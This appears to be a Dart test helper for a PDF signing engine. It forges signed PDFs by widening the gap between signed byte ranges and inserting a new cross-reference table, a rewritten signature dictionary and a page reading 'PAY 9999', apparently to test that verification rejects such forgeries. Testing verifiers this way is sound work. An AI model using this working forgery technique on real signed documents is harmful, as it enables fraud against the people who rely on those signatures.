// A forged copy of a file the engine signed, made without the signing key.
//
// The two signed ranges keep their bytes, so the digest still matches. The gap
// between them grows, and the grown gap holds a cross-reference table at the
// offset the signed `startxref` names, a second signature dictionary with a
// /ByteRange that states the new gap, and a page that shows other text.

import 'dart:convert';
import 'dart:typed_data';

/// The text the forged page shows.
const forgedText = 'PAY 9999';

/// The number and body of the newest signature dictionary of [signed].
(int, String) signatureObject(Uint8List signed) {
  final match = RegExp(
    r'\n(\d+) 0 obj\s(<<(?:(?!endobj)[\s\S])*?/ByteRange[\s\S]*?>>)\s*endobj',
  ).allMatches(latin1.decode(signed)).last;
  return (int.parse(match[1]!), match[2]!);
}

/// The number of [file]'s catalog, as its newest trailer names it.
int catalogNumber(Uint8List file) => int.parse(
  RegExp(r'/Root (\d+) 0 R').allMatches(latin1.decode(file)).last[1]!,
);

/// The number of [file]'s newest page object. The match starts at a line: a
/// signed file holds thousands of zeros, and each digit of them would
/// otherwise start a match of its own.
int pageNumber(Uint8List file) => int.parse(
  RegExp(
    r'(?:^|\n)(\d+) 0 obj\s*<<(?:(?!endobj)[\s\S])*?/Type\s*/Page(?![a-zA-Z])',
  ).allMatches(latin1.decode(file)).last[1]!,
);

/// The body of the newest definition of object [id] in [file].
String objectBody(Uint8List file, int id) => RegExp(
  '\\n$id 0 obj\\s([\\s\\S]*?)\\sendobj',
).allMatches(latin1.decode(file)).last[1]!.trim();

/// [file] with [objects] appended as one more update, table and trailer.
Uint8List appendUpdate(Uint8List file, Map<int, String> objects) {
  final text = latin1.decode(file);
  final previous = RegExp(r'startxref\s+(\d+)').allMatches(text).last[1]!;
  final size = [
    int.parse(RegExp(r'/Size (\d+)').allMatches(text).last[1]!),
    for (final id in objects.keys) id + 1,
  ].reduce((a, b) => a > b ? a : b);
  final out = StringBuffer(text)..write('\n');
  final entries = StringBuffer('xref\n');
  for (final MapEntry(key: id, value: body) in objects.entries) {
    entries.write('$id 1\n${'${out.length}'.padLeft(10, '0')} 00000 n \n');
    out.write('$id 0 obj\n$body\nendobj\n');
  }
  final at = out.length;
  out.write(
    '${entries}trailer\n<< /Size $size /Root ${catalogNumber(file)} 0 R '
    '/Prev $previous >>\nstartxref\n$at\n%%EOF\n',
  );
  return latin1.encode(out.toString());
}

/// [signed] with its newest signature wrapped around forged objects.
///
/// [keepContents] leaves the signature's own `/Contents` string at the start
/// of the gap. [moved] counts signed bytes moved from the second range to the
/// first (negative: from the first to the second), so the gap starts that far
/// off its `<`. [prefix] puts a second header before the signed bytes, so the
/// first range starts past byte 0.
Uint8List forgeSignature(
  Uint8List signed, {
  bool keepContents = true,
  int moved = 0,
  bool prefix = false,
}) {
  final file = latin1.decode(signed);
  final range = RegExp(
    r'/ByteRange \[\s*0\s+(\d+)\s+(\d+)\s+\d+\s*\]',
  ).allMatches(file).last;
  final gapStart = int.parse(range[1]!);
  final gapEnd = int.parse(range[2]!);
  final contents = file.substring(gapStart, gapEnd);
  final table = int.parse(
    RegExp(r'startxref\s+(\d+)').allMatches(file).last[1]!,
  );

  final head = prefix ? '%PDF-1.7\n' : '';
  final firstRange = moved >= 0
      ? file.substring(0, gapStart) + file.substring(gapEnd, gapEnd + moved)
      : file.substring(0, gapStart + moved);
  final secondRange = moved >= 0
      ? file.substring(gapEnd + moved)
      : file.substring(gapStart + moved, gapStart) + file.substring(gapEnd);
  final start = head.length + firstRange.length;

  // The newest definition of each object, where it sits in the forged file.
  final bodies = <int, String>{};
  final offsets = <int, int>{};
  for (final m in RegExp(
    r'\n(\d+) 0 obj\s([\s\S]*?)\sendobj',
  ).allMatches(file)) {
    final id = int.parse(m[1]!);
    bodies[id] = m[2]!.trim();
    offsets[id] = m.start + 1; // past the line break
  }
  final signatureId = bodies.keys.lastWhere(
    (id) => bodies[id]!.contains('/ByteRange'),
  );
  final pageId = bodies.keys.firstWhere(
    (id) => RegExp(r'/Type\s*/Page(?![a-zA-Z])').hasMatch(bodies[id]!),
  );
  final textId = bodies.keys.reduce((a, b) => a > b ? a : b) + 1;
  final size = textId + 1;

  final stream = 'BT /F1 48 Tf 72 700 Td ($forgedText) Tj ET';
  final page = bodies[pageId]!;
  String forged(int secondStart) {
    final ranges = [
      head.length,
      firstRange.length,
      secondStart,
      secondRange.length,
    ].map((v) => '$v'.padLeft(10)).join(' ');
    final objects = {
      signatureId:
          '<< /Type /Sig /Filter /Adobe.PPKLite '
          '/SubFilter /adbe.pkcs7.detached /ByteRange [$ranges] '
          '/Contents $contents /M (D:20260101000000Z) >>',
      pageId:
          '${page.substring(0, page.lastIndexOf('>>'))} /Contents $textId 0 R '
          '/Resources << /Font << /F1 << /Type /Font /Subtype /Type1 '
          '/BaseFont /Helvetica >> >> >> >>',
      textId: '<< /Length ${stream.length} >>\nstream\n$stream\nendstream',
    };
    final written = {
      for (final e in objects.entries)
        e.key: '${e.key} 0 obj\n${e.value}\nendobj\n',
    };

    String entry(int offset) => '${'$offset'.padLeft(10, '0')} 00000 n \n';
    final trailer = 'trailer\n<< /Size $size /Root 1 0 R >>\n';
    final xrefHead = 'xref\n0 $size\n0000000000 65535 f \n';
    var next = table + xrefHead.length + 20 * (size - 1) + trailer.length;
    final at = <int, int>{};
    for (final e in written.entries) {
      at[e.key] = next;
      next += e.value.length;
    }
    final xref = StringBuffer(xrefHead);
    for (var id = 1; id < size; id++) {
      final old = offsets[id];
      final offset =
          at[id] ??
          (old == null
              ? null
              : old < gapStart + (moved < 0 ? moved : 0)
              ? old + head.length
              : old - gapEnd + secondStart - moved);
      xref.write(offset == null ? '0000000000 00000 f \n' : entry(offset));
    }

    final kept = keepContents && moved == 0 ? contents : '';
    final gap =
        '$kept${' ' * (table - start - kept.length)}'
        '$xref$trailer${written.values.join()}';
    return gap;
  }

  final gap = forged(start + forged(0).length);
  return latin1.encode('$head$firstRange$gap$secondRange');
}
